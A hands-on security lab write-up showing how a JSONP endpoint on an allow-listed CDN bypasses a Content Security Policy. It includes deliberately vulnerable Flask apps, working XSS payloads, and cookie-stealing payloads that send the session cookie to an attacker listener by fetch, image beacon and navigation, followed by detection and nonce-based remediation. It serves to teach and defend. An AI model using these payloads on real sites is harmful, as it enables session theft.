# Lab: CSP Bypass with JSONP

Execute JavaScript on a page whose Content Security Policy forbids inline script and allows exactly one extra origin — by borrowing that origin's JSONP endpoint to smuggle your code past the policy, and then measuring precisely how much of the attack the policy still stops.

> [!warning] Authorized use only
> Run this only against the two disposable services described below, both bound to `127.0.0.1`. The
> search page reflects unescaped input by design and sets a non-`HttpOnly` cookie so it can be
> stolen; do not reuse either service, or its port, for anything else.

**Module:** Client-Side Attacks · **Target:** self-hosted Flask pair (`cspapp.py` + `cdn.py`, written below) · **Difficulty:** Advanced · **Time:** ~65 min · **OWASP:** A05:2021

> [!important] Evidence provenance
> Every console line, CSP violation message and log entry in this note was **captured on the
> authoring host** in **Google Chrome 151.0.7922.108** (`--headless=new`), driven over the Chrome
> DevTools Protocol by the Node script from
> [[Practical-Labs/Lab-DOM-XSS-Sink-Hunting|Lab: DOM XSS Sink Hunting]].
> The violation texts are Chrome's, verbatim; Firefox and Safari word them differently.

---

## Objective

By the end you will have executed attacker-chosen JavaScript on an origin protected by
`script-src 'self' <one CDN>`, read a session cookie from it, and delivered that cookie to a server
you control — and you will be able to state exactly which three exfiltration channels the policy
blocked and which one it did not, with the browser's own error text as evidence.

The concrete artefact is the line `[21:09:10] GET /nav?c=session=sess_9f2b41c7ad` in the attacker's
listener log, next to two captured CSP violation reports proving the two obvious exfiltration paths
were refused.

---

## Prerequisites

Knowledge:

- [[Content-Security-Policy]] — directives, fallback to `default-src`, and what `'self'` means.
- [[Content-Security-Policy-Bypass]] — the bypass families, of which JSONP is one.
- [[Cross-Site-Scripting(XSS)]] — you need a reflection to inject the `<script>` tag in the first place.
- What JSONP is: a pre-`fetch` cross-origin idiom where the server wraps JSON in a caller-named
  function so it can be loaded as a `<script>`.

Tooling:

- `python3` with Flask. Verified on **Python 3.13.14**, **Flask 3.1.3**.
- **Google Chrome or Chromium.** Verified on Chrome 151.0.7922.108.
- `node` for `cdp/drive.js` — the CDP driver is printed in full in
  [[Practical-Labs/Lab-DOM-XSS-Sink-Hunting|Lab: DOM XSS Sink Hunting]] step 5. Copy that file into `~/labs/awast/cdp/drive.js` before starting.
- The `collector.py` listener from
  [[Practical-Labs/Lab-Host-Header-Password-Reset|Lab: Host Header Password Reset]], on port 5102.
- **Burp Suite is not installed on the authoring host.** Burp's role here would be Repeater plus the
  browser; the browser is doing all the interesting work, so nothing is lost. What *is* worth knowing:
  Google's **CSP Evaluator** flags host-allow-listed origins that are known to serve JSONP, and the
  research behind it found such endpoints on a large share of the most-allow-listed CDNs. Cite it in
  a report rather than asserting a specific endpoint is still live — JSONP endpoints get retired, and
  a claim about a third party you have not just tested is a claim you cannot support.

---

## Environment Setup

### 1. Ports

```bash
ss -tlnp | grep -E ':(5102|5115|5116|5117|9222)\b' || echo 'ports 5102, 5115, 5116, 5117 and 9222 are free'
mkdir -p ~/labs/awast && cd ~/labs/awast
```

| Port | Service | Role |
| --- | --- | --- |
| 5115 | `cspapp.py` | The protected application: reflected XSS behind a CSP |
| 5116 | `cdn.py` | The allow-listed CDN origin, hosting JSONP |
| 5117 | `cspapp_fixed.py` | The remediated build |
| 5102 | `collector.py` | Attacker listener (from the host-header lab) |

### 2. The protected application

Save as `cspapp.py`. The reflection on line `q = request.args.get("q", "")` is the injection point;
the CSP header is what is supposed to make it harmless.

```python
#!/usr/bin/env python3
"""Deliberately vulnerable search page behind a CSP. Authorised lab use only."""
from flask import Flask, request, Response

app = Flask(__name__)

CSP = ("default-src 'self'; "
       "script-src 'self' http://127.0.0.1:5116; "
       "object-src 'none'; base-uri 'none'; frame-ancestors 'none'")

PAGE = """<!doctype html>
<html><head><title>Acme Search</title></head>
<body>
<h1>Acme Search</h1>
<form action="/search"><input name="q" value=""><button>Search</button></form>
<p>You searched for: %s</p>
<div id="results"></div>
<script src="/static/app.js"></script>
</body></html>"""

APP_JS = """// A small helper the page exposes globally. Perfectly ordinary code —
// and a CSP-bypass gadget the moment an attacker can choose what calls it.
window.acme = {
  render: function (payload) {
    document.getElementById('results').innerHTML = payload.html || '';
  },
  version: '2.6.1'
};
console.log('acme helpers loaded, version ' + window.acme.version);
"""

@app.get("/search")
def search():
    q = request.args.get("q", "")             # VULNERABLE: reflected without escaping
    r = Response(PAGE % q, mimetype="text/html")
    r.headers["Content-Security-Policy"] = CSP
    r.set_cookie("session", "sess_9f2b41c7ad", httponly=False, samesite="Lax")
    return r

@app.get("/static/app.js")
def appjs():
    return Response(APP_JS, mimetype="application/javascript")

@app.post("/csp-report")
def csp_report():
    print("[CSP REPORT] %s" % request.get_data(as_text=True), flush=True)
    return "", 204

if __name__ == "__main__":
    app.run(host="127.0.0.1", port=5115)
```

### 3. The allow-listed CDN

Save as `cdn.py`. Two JSONP endpoints: `v1` with no validation at all, `v2` with the restriction most
developers reach for.

```python
#!/usr/bin/env python3
"""A CDN origin that an application allow-lists in its CSP, and which happens
to expose a JSONP endpoint. Authorised lab use only."""
import json, re
from flask import Flask, request, Response

app = Flask(__name__)
CONFIG = {"region": "eu-west-1", "features": ["search", "export"], "cdn": "2.6.1"}

@app.get("/api/v1/config")
def v1():
    """No validation at all on the callback name."""
    cb = request.args.get("callback", "cb")
    body = dict(CONFIG)
    if "data" in request.args:
        body["html"] = request.args["data"]
    return Response("/**/ %s(%s);" % (cb, json.dumps(body)),
                    mimetype="application/javascript")

@app.get("/api/v2/config")
def v2():
    """Callback restricted to an identifier path — still enough for a gadget call."""
    cb = request.args.get("callback", "cb")
    if not re.fullmatch(r"[A-Za-z0-9_$][A-Za-z0-9_$.]{0,63}", cb):
        return Response('console.error("invalid callback");', mimetype="application/javascript")
    body = dict(CONFIG)
    if "data" in request.args:
        body["html"] = request.args["data"]
    return Response("/**/ %s(%s);" % (cb, json.dumps(body)),
                    mimetype="application/javascript")

if __name__ == "__main__":
    app.run(host="127.0.0.1", port=5116)
```

### 4. Start everything and verify the policy is really being sent

```bash
setsid python3 cspapp.py    > cspapp.log 2>&1 &
setsid python3 cdn.py       > cdn.log    2>&1 &
setsid python3 collector.py > collector.log 2>&1 &
sleep 3
curl -s -D - -o /dev/null 'http://127.0.0.1:5115/search?q=test' | grep -iE 'HTTP/|content-security|set-cookie'
```

```text
HTTP/1.1 200 OK
Content-Security-Policy: default-src 'self'; script-src 'self' http://127.0.0.1:5116; object-src 'none'; base-uri 'none'; frame-ancestors 'none'
Set-Cookie: session=sess_9f2b41c7ad; Path=/; SameSite=Lax
```

Never begin a CSP test without this step. Half of "CSP bypasses" reported in the wild are policies
that were never enforced — sent report-only, sent in a `<meta>` tag after the first script, or not
sent on the vulnerable route at all.

A helper for the walkthrough, since every payload has to be percent-encoded:

```bash
U(){ python3 -c "import urllib.parse,sys;print(urllib.parse.quote(sys.argv[1],safe=''))" "$1"; }
```

---

## Walkthrough

### 1. Confirm the reflection, and confirm the policy stops the obvious payload

```bash
node cdp/drive.js "http://127.0.0.1:5115/search?q=$(U '<script>console.log("INLINE RAN")</script>')" 3000 \
  --eval 'document.querySelector("p").textContent'
```

```text
  log[error/security]: Executing inline script violates the following Content Security Policy directive 'script-src 'self' http://127.0.0.1:5116'. Either the 'unsafe-inline' keyword, a hash ('sha256-UXTGKxx8skp27ETnDNgcixXlFDAPc5XskWkryEYY+/0='), or a nonce ('nonce-...') is required to enable inline execution. The action has been blocked.
  console.log: acme helpers loaded, version 2.6.1
  eval -> "You searched for: console.log(\"INLINE RAN\")"
```

Two facts, both essential. The reflection is real — the `<script>` element was parsed into the DOM, so
the injection point is unfiltered. And the policy is enforced — the browser refused to run it. Note
that the error message hands you the SHA-256 hash of the blocked script; a developer who pastes that
into the policy to "fix the console error" has just allow-listed the attacker's payload permanently.

### 2. Confirm the allow-list is a real boundary

```bash
node cdp/drive.js "http://127.0.0.1:5115/search?q=$(U '<script src="http://127.0.0.1:5102/evil.js"></script>')" 3000
```

```text
  log[error/security]: Loading the script 'http://127.0.0.1:5102/evil.js' violates the following Content Security Policy directive: "script-src 'self' http://127.0.0.1:5116". Note that 'script-src-elem' was not explicitly set, so 'script-src' is used as a fallback. The action has been blocked.
```

Your own origin is blocked. Only `'self'` and `http://127.0.0.1:5116` may serve script. So the whole
attack reduces to one question: **can that one allow-listed origin be persuaded to serve code you
wrote?**

### 3. Enumerate the allow-listed origin

This is the reconnaissance step that decides the outcome, and it happens against the *third party*,
not the target. On a real engagement you would fetch each allow-listed host's known API paths, its
`/robots.txt`, its published SDK documentation, and any JavaScript the target itself loads from it,
looking for a response whose shape is `callbackName(json);`. Here:

```bash
curl -s 'http://127.0.0.1:5116/api/v1/config?callback=myCallback'
```

```text
/**/ myCallback({"region": "eu-west-1", "features": ["search", "export"], "cdn": "2.6.1"});
```

The `callback` value is reflected into the response body **as code**, at the start of a statement. It
is not data. That is a JSONP endpoint, and it is a script-execution primitive on an allow-listed
origin.

> [!note] The `/**/` prefix is a defence, and it is not this one
> Serving `/**/` before the callback defeats a UTF-7 / charset-confusion trick used to turn JSONP
> responses into an XSS on the *CDN's* own origin. It does nothing whatsoever about callback-name
> injection, which is what you are about to do. Seeing that prefix means someone thought about JSONP
> security once — not that they solved it.

### 4. Execute arbitrary code through the callback name

The callback name is spliced straight into JavaScript source, so anything that is valid JavaScript up
to the `(` works. `//` comments out the trailing `({...});`:

```http
GET /search?q=%3Cscript%20src%3D%22http%3A%2F%2F127.0.0.1%3A5116%2Fapi%2Fv1%2Fconfig%3Fcallback%3Dconsole.log(document.cookie)%2F%2F%22%3E%3C%2Fscript%3E HTTP/1.1
Host: 127.0.0.1:5115
```

```bash
node cdp/drive.js "http://127.0.0.1:5115/search?q=$(U '<script src="http://127.0.0.1:5116/api/v1/config?callback=console.log(document.cookie)//"></script>')" 3500
```

```text
  console.log: session=sess_9f2b41c7ad
  console.log: acme helpers loaded, version 2.6.1
```

The first line is yours. The CDN served this to the browser:

```javascript
/**/ console.log(document.cookie)//({"region": "eu-west-1", "features": ["search", "export"], "cdn": "2.6.1"});
```

CSP was satisfied — the script came from an allow-listed origin — and the code was the attacker's.
That is the bypass, in one request, against a policy that many teams would call strict.

### 5. Try to get the cookie out — and watch CSP fight back

Executing code is not the same as achieving impact. `script-src` says nothing about where data may
*go*; the other directives do, and here they all fall back to `default-src 'self'`.

**Channel 1 — `fetch()`:**

```bash
node cdp/drive.js "http://127.0.0.1:5115/search?q=$(U '<script src="http://127.0.0.1:5116/api/v1/config?callback=fetch(%22http://127.0.0.1:5102/f?c=%22%2bdocument.cookie).catch(e=>console.log(%22fetch+failed%22))//"></script>')" 3500
```

```text
  log[error/security]: Connecting to 'http://127.0.0.1:5102/f?c=session=sess_9f2b41c7ad' violates the following Content Security Policy directive: "default-src 'self'". Note that 'connect-src' was not explicitly set, so 'default-src' is used as a fallback. The action has been blocked.
  log[error/javascript]: Fetch API cannot load http://127.0.0.1:5102/f?c=session=sess_9f2b41c7ad. Refused to connect because it violates the document's Content Security Policy.
  console.log: fetch failed
```

**Channel 2 — an image beacon:**

```bash
node cdp/drive.js "http://127.0.0.1:5115/search?q=$(U '<script src="http://127.0.0.1:5116/api/v1/config?callback=(new Image).src=%22http://127.0.0.1:5102/i?c=%22%2bdocument.cookie//"></script>')" 3500
```

```text
  log[error/security]: Loading the image 'http://127.0.0.1:5102/i?c=session=sess_9f2b41c7ad' violates the following Content Security Policy directive: "default-src 'self'". Note that 'img-src' was not explicitly set, so 'default-src' is used as a fallback. The action has been blocked.
```

**Channel 3 — top-level navigation:**

```bash
node cdp/drive.js "http://127.0.0.1:5115/search?q=$(U '<script src="http://127.0.0.1:5116/api/v1/config?callback=location=%22http://127.0.0.1:5102/nav?c=%22%2bdocument.cookie//"></script>')" 3500
tail -6 collector.log
```

```text
[21:09:10] GET /nav?c=session=sess_9f2b41c7ad
    Host: 127.0.0.1:5102
    User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) HeadlessChrome/151.0.0.0 Safari/537.36
    Referer: http://127.0.0.1:5115/
    Cookie: session=sess_9f2b41c7ad
```

No violation, no error — the cookie is on the attacker's server. **CSP does not restrict top-level
navigation.** The `navigate-to` directive that would have covered this appeared in earlier drafts and is **not** in
the published CSP Level 3 specification, whose only navigation directives are `form-action` and
`frame-ancestors`. This is the single
most useful fact in the lab: a strict policy converts "silent exfiltration" into "exfiltration that
navigates the victim away", which is noisier but entirely effective.

The captured `Referer` is worth noting too: it is `http://127.0.0.1:5115/` rather than the full URL,
because Chrome's default referrer policy is `strict-origin-when-cross-origin`. See [[Referrer-Policy]].

### 6. The harder case: a validated callback name

Most developers who have heard of this bug restrict the callback to an identifier. `v2` does exactly
that — `^[A-Za-z0-9_$][A-Za-z0-9_$.]{0,63}$`:

```bash
curl -s 'http://127.0.0.1:5116/api/v2/config?callback=alert(1)//'
```

```text
console.error("invalid callback");
```

You can no longer write code — but you can still choose **which existing function is called, and with
what argument**, because the endpoint also reflects `data` into the JSON body. The page's own
`window.acme.render` helper is a perfect gadget:

```javascript
window.acme = {
  render: function (payload) {
    document.getElementById('results').innerHTML = payload.html || '';
  }, ...
```

```bash
node cdp/drive.js "http://127.0.0.1:5115/search?q=$(U '<script defer src="http://127.0.0.1:5116/api/v2/config?callback=acme.render&data=%3Cimg+src%3Dhttp%3A%2F%2F127.0.0.1%3A5102%2Fpix+onerror%3D%22location%3D%27http%3A%2F%2F127.0.0.1%3A5102%2Fgadget%27%22%3E%3Cb%3EDEFACED%3C%2Fb%3E"></script>')" 4000 \
  --eval 'document.getElementById("results").innerHTML'
```

```text
  console.log: acme helpers loaded, version 2.6.1
  log[error/security]: Loading the image 'http://127.0.0.1:5102/pix' violates the following Content Security Policy directive: "default-src 'self'". Note that 'img-src' was not explicitly set, so 'default-src' is used as a fallback. The action has been blocked.
  log[error/security]: Executing inline event handler violates the following Content Security Policy directive 'script-src 'self' http://127.0.0.1:5116'. Either the 'unsafe-inline' keyword, a hash ('sha256-...'), or a nonce ('nonce-...') is required to enable inline execution. Note that hashes do not apply to event handlers, style attributes and javascript: navigations unless the 'unsafe-hashes' keyword is present. The action has been blocked.
  eval -> "<img src=\"http://127.0.0.1:5102/pix\" onerror=\"location='http://127.0.0.1:5102/gadget'\"><b>DEFACED</b>"
```

Report that result precisely, because it is genuinely mixed: the gadget call **succeeded** and
attacker HTML is in the DOM (content injection, defacement, dangling-markup data theft), but the
`onerror` handler was **blocked** by `script-src` and the external image was **blocked** by the
`img-src` fallback. Under this policy the validated endpoint yields HTML injection, not script
execution. Under a policy with `'unsafe-inline'`, or `img-src *`, or a client-side template framework
that would compile the injected markup, the same gadget is full XSS.

> [!note] `defer` is load-bearing
> Without it the injected `<script>` runs before `/static/app.js`, and the console shows
> `Uncaught ReferenceError: acme is not defined` — captured verbatim on the first attempt here.
> Injected scripts execute in document order. When a gadget call fails, check *when* it ran before
> concluding the gadget is absent.

### 7. Why it worked

A host-based `script-src` allow-list answers "where did this script come from?" and never "who wrote
it?". Those are different questions whenever the allow-listed origin has any endpoint that reflects
input into a script response — JSONP, a templated `.js`, an open redirect on the CDN that bounces to
an attacker origin, or an outdated copy of a framework with a known bypass gadget. Allow-listing an
origin allow-lists **everything that origin will ever serve**, including the parts of it a different
team maintains.

That is why the current W3C guidance and Google's own research push nonces and hashes over host
allow-lists. A nonce answers the second question directly: this specific element was emitted by the
page's own template, in this specific response.

---

## Expected Result

> [!success] Proof of exploitation
> Against `script-src 'self' http://127.0.0.1:5116`, an inline `<script>` and a script from a
> non-allow-listed origin were both blocked with captured CSP violation messages, while
> `<script src="http://127.0.0.1:5116/api/v1/config?callback=console.log(document.cookie)//">`
> executed and logged `session=sess_9f2b41c7ad`. Exfiltration via `fetch()` and via an image beacon
> were both refused by the `default-src 'self'` fallback, with the browser's own messages captured;
> exfiltration by top-level navigation succeeded, producing
> `[21:09:10] GET /nav?c=session=sess_9f2b41c7ad` in the attacker's listener log. Against the
> callback-validating `v2` endpoint, the page's `acme.render` gadget still injected
> `<img src="…"><b>DEFACED</b>` into `#results`, but both its inline handler and its external image
> were blocked. After switching to a nonce-based policy with output encoding, the identical payload
> appeared only as inert text.

---

## Detection

| Source | Signal |
| --- | --- |
| **CSP violation reports** (`report-uri` / `report-to`) | By far the strongest signal, and the one this policy is missing. Steps 1, 2, 5 and 6 each generate a report containing `blocked-uri`, `violated-directive` and `document-uri`. A spike in `script-src-elem` violations on one URL is an XSS attempt in progress. |
| Application access log | The reflection is in the query string, so the payload **is** in the access log: `GET /search?q=%3Cscript%20src%3D…`. Grep for `%3Cscript`, `callback=`, and `//%22%3E`. |
| CDN / third-party access log | Requests to the JSONP endpoint whose `callback` is not an identifier, or whose `Referer` is a customer origin rather than the CDN's own. The CDN operator can detect this even when the target cannot. |
| Egress / proxy logs | The navigation in step 5 is a full page load to an unknown host with a session identifier in the query. Trivially visible at the network edge — unlike the `fetch()` that CSP blocked. |
| Cookie telemetry | The same session value presented from a second IP/ASN shortly after. |

What a defender would **not** see:

- **Nothing at all, if the policy has no reporting endpoint.** A blocked violation is silent by
  default; the browser tells the user's console and no one else. Deploying CSP without
  `report-to` throws away most of its diagnostic value.
- The JSONP request itself. It is issued by the browser to a *third-party* origin, so it never
  touches the application's servers, its WAF, or its logs.
- Anything in the step-6 gadget case beyond the two violation reports — the HTML injection itself is
  a DOM mutation with no server round-trip.

---

## Remediation

Save as `cspapp_fixed.py` and run on port 5117:

```python
#!/usr/bin/env python3
"""Fixed search page: output encoding plus a nonce-based, strict-dynamic CSP.
Authorised lab use only."""
import base64, html, os
from flask import Flask, request, Response

app = Flask(__name__)

PAGE = """<!doctype html>
<html><head><title>Acme Search</title></head>
<body>
<h1>Acme Search</h1>
<p>You searched for: %s</p>
<div id="results"></div>
<script nonce="%s" src="/static/app.js"></script>
</body></html>"""

@app.get("/search")
def search():
    nonce = base64.b64encode(os.urandom(16)).decode()
    q = html.escape(request.args.get("q", ""), quote=True)     # 1. encode on output
    r = Response(PAGE % (q, nonce), mimetype="text/html")
    # 2. No host allow-list at all: only scripts carrying this nonce may run,
    #    and 'strict-dynamic' lets those scripts load their own dependencies.
    r.headers["Content-Security-Policy"] = (
        "script-src 'nonce-%s' 'strict-dynamic'; object-src 'none'; base-uri 'none'; "
        "require-trusted-types-for 'script'; report-uri /csp-report" % nonce)
    return r

@app.get("/static/app.js")
def appjs():
    return Response("console.log('acme helpers loaded (fixed build)');",
                    mimetype="application/javascript")

@app.post("/csp-report")
def report():
    print("[CSP REPORT] %s" % request.get_data(as_text=True), flush=True)
    return "", 204

if __name__ == "__main__":
    app.run(host="127.0.0.1", port=5117)
```

```bash
setsid python3 cspapp_fixed.py > cspapp_fixed.log 2>&1 &
sleep 3
curl -s -D - -o /dev/null 'http://127.0.0.1:5117/search?q=x' | grep -i 'content-security'
node cdp/drive.js "http://127.0.0.1:5117/search?q=$(U '<script src="http://127.0.0.1:5116/api/v1/config?callback=console.log(document.cookie)//"></script>')" 3500 \
  --eval 'document.querySelector("p").textContent'
```

```text
Content-Security-Policy: script-src 'nonce-FA36gZPeshrPQvhwFSLIOw==' 'strict-dynamic'; object-src 'none'; base-uri 'none'; require-trusted-types-for 'script'; report-uri /csp-report
  console.log: acme helpers loaded (fixed build)
  eval -> "You searched for: <script src=\"http://127.0.0.1:5116/api/v1/config?callback=console.log(document.cookie)//\"></script>"
```

The payload survives only as text. Even if a future regression removes the encoding, the injected
element carries no nonce and will not run.

Controls in priority order:

1. **Fix the injection.** Contextual output encoding — `html.escape` here — removes the vulnerability;
   CSP only mitigates it. A CSP-only "fix" leaves you one policy-relaxation ticket away from a live XSS.
2. **Replace the host allow-list with a per-response nonce plus `'strict-dynamic'`.** This is the
   change that makes JSONP on a third-party origin irrelevant, and it is what W3C CSP Level 3 and
   Google's CSP guidance both recommend. The nonce must be cryptographically random per response and
   must never be reused or cached.
3. **Audit every remaining allow-listed origin for script-reflecting endpoints** if you cannot adopt
   nonces yet. Run Google's CSP Evaluator over the policy, and re-run it whenever the policy changes.
4. **Set `object-src 'none'` and `base-uri 'none'`.** Without `base-uri`, an injected `<base>` tag
   redirects every relative script URL to an attacker origin, defeating the nonce.
5. **Add `report-to` / `report-uri`.** Detection is a deliverable of the policy, not a side effect.
6. **Constrain exfiltration explicitly** — set `connect-src`, `img-src`, `form-action` and
   `frame-ancestors` rather than relying on the `default-src` fallback, and accept that top-level
   navigation is out of scope for CSP.
7. **Remove the gadget.** `window.acme.render` writing `innerHTML` from an argument is a liability
   independent of CSP; see [[DOM-Based-Cross-Site-Scripting]].

The tempting-but-wrong fix is to keep the host allow-list and validate the callback name on the CDN.
Step 6 shows why: validation narrows the primitive from "run any code" to "call any function with an
attacker-chosen argument", and any application with a `render`-style helper turns that back into
impact. Validation on the CDN also cannot be verified by the application that depends on it.

---

## Cleanup

```bash
for p in cspapp.py cspapp_fixed.py cdn.py collector.py; do pgrep -f "$p" | xargs -r kill; done
pgrep -f 'remote-debugging-port=9222' | xargs -r kill
rm -f ~/labs/awast/cspapp.log ~/labs/awast/cspapp_fixed.log ~/labs/awast/cdn.log ~/labs/awast/collector.log
rm -rf /tmp/cdp-*
```

`collector.log` contains the stolen session cookie in the clear — treat it as a credential and delete
it. Clear the shell history lines containing `sess_9f2b41c7ad` as well.

---

## Troubleshooting

| Symptom | Cause | Fix |
| --- | --- | --- |
| No CSP violation messages appear | The header is not being sent on that route | Re-run the `curl -D -` check from setup step 4 before anything else |
| The inline payload executes | The policy contains `'unsafe-inline'`, or was sent report-only | Check the exact header value; `Content-Security-Policy-Report-Only` never blocks |
| `Uncaught ReferenceError: acme is not defined` | The injected script ran before the page's own script | Add `defer` to the injected `<script>`, as in step 6 |
| The gadget call runs but nothing visible happens | The gadget's argument name does not match what the JSONP endpoint emits | Fetch the JSONP URL with `curl` and read the JSON keys before choosing the gadget |
| The v1 payload is rejected by the shell | Unencoded `&`, `"` or `+` in the query string | Use the `U()` helper; `+` inside a payload must be `%2b` |
| Chrome hangs on start | Port 9222 already held | `pgrep -f 9222 \| xargs -r kill` |

---

## References

- W3C, *Content Security Policy Level 3* — `script-src`, `'strict-dynamic'`, nonces, and the fallback to `default-src`. <https://www.w3.org/TR/CSP3/>
- MDN, *Content-Security-Policy* — per-directive reference and browser support. <https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Content-Security-Policy>
- MDN, `script-src` — including the note that hashes do not apply to inline event handlers without `'unsafe-hashes'`. <https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Content-Security-Policy/script-src>
- Google, *CSP Evaluator* — flags host allow-lists that are known to be bypassable. <https://csp-evaluator.withgoogle.com/>
- Google web.dev, *Mitigate cross-site scripting with a strict Content Security Policy* — the nonce + `'strict-dynamic'` pattern used in the fix. <https://web.dev/articles/strict-csp>
- OWASP *Content Security Policy Cheat Sheet*. <https://cheatsheetseries.owasp.org/cheatsheets/Content_Security_Policy_Cheat_Sheet.html>
- **CWE-79**, *Cross-site Scripting*, and **CWE-693**, *Protection Mechanism Failure*. <https://cwe.mitre.org/data/definitions/693.html>

---

## Related

- [[Content-Security-Policy]] — directive-by-directive reference, and how to read a policy before attacking it.
- [[Content-Security-Policy-Bypass]] — the other bypass families: `'unsafe-eval'`, framework gadgets, `base-uri`, dangling markup, and path-relaxation tricks.
- [[Cross-Site-Scripting(XSS)]] — the injection this policy is defending against.
- [[DOM-Based-Cross-Site-Scripting]] — the `innerHTML` gadget that made step 6 work.
- [[Referrer-Policy]] — why the captured `Referer` was an origin rather than a full URL.
- [[Practical-Labs/Lab-Juice-Shop-XSS-and-CSP|Lab: Juice Shop XSS and CSP]] — the same class against a third-party target.
- [[Practical-Labs/Lab-DOM-XSS-Sink-Hunting|Lab: DOM XSS Sink Hunting]] — source of the `cdp/drive.js` driver this lab depends on.
- [[Practical-Labs/Lab-Template|Lab Template]] — the scaffold this lab follows.
